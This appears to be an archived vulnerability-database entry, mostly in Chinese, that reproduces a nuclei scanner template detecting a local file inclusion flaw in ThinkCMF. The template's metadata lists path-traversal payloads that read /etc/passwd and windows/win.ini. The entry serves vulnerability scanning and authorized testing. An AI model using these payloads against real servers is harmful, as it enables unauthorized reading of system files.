---
title: 'thinkcmf-lfi: ThinkCMF - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ThinkCMF
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/thinkcmf/thinkcmf-lfi.yaml
biupoc_url: https://poc.biu.life/ti/XD8xIg0mn1RtTdaDdT8CS0EL8dVnKRq1gM0hb_ctCCnZYXoMjeG6OEuuzVn54F6dWpRvL9sKSFySpnZ5_7pSJitP
references:
- https://beaglesecurity.com/blog/vulnerability/thinkcmf-lfi.html
- https://github.com/Elsfa7-110/kenzer-templates
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
---

# thinkcmf-lfi: ThinkCMF - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XD8xIg0mn1RtTdaDdT8CS0EL8dVnKRq1gM0hb_ctCCnZYXoMjeG6OEuuzVn54F6dWpRvL9sKSFySpnZ5_7pSJitP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ThinkCMF
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ThinkCMF is vulnerable to local file inclusion.

## PoC

```yaml
id: thinkcmf-lfi

info:
  name: ThinkCMF - Local File Inclusion
  author: pikpikcu
  severity: high
  description: ThinkCMF is vulnerable to local file inclusion.
  reference:
    - https://www.freebuf.com/vuls/217586.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
    win-payload: ../../../../../../../../../../../../../../../../windows/win.ini
    unix-payload: ../../../../../../../../../../../../../../../../etc/passwd
  tags: thinkcmf,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/?a=display&templateFile=README.md"

    matchers-condition: and
    matchers:
      - type: word
        condition: and
        words:
          - "ThinkCMF"
          - "## README"
          - "## UPDATE"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100dd2ae845c411e68e3a9e94d8990f26e2724752ac7c1a289fa99d158db9d40094022100d7c30340a15c0d70484042e851c28f92ee01065908c37f8b4523ffca09a8fb45:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_thinkcmf-lfi-thinkcmf-local-file-inclusion.yaml`](../../pocs/2025/2025_thinkcmf-lfi-thinkcmf-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/thinkcmf/thinkcmf-lfi.yaml
- https://beaglesecurity.com/blog/vulnerability/thinkcmf-lfi.html
- https://github.com/Elsfa7-110/kenzer-templates
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
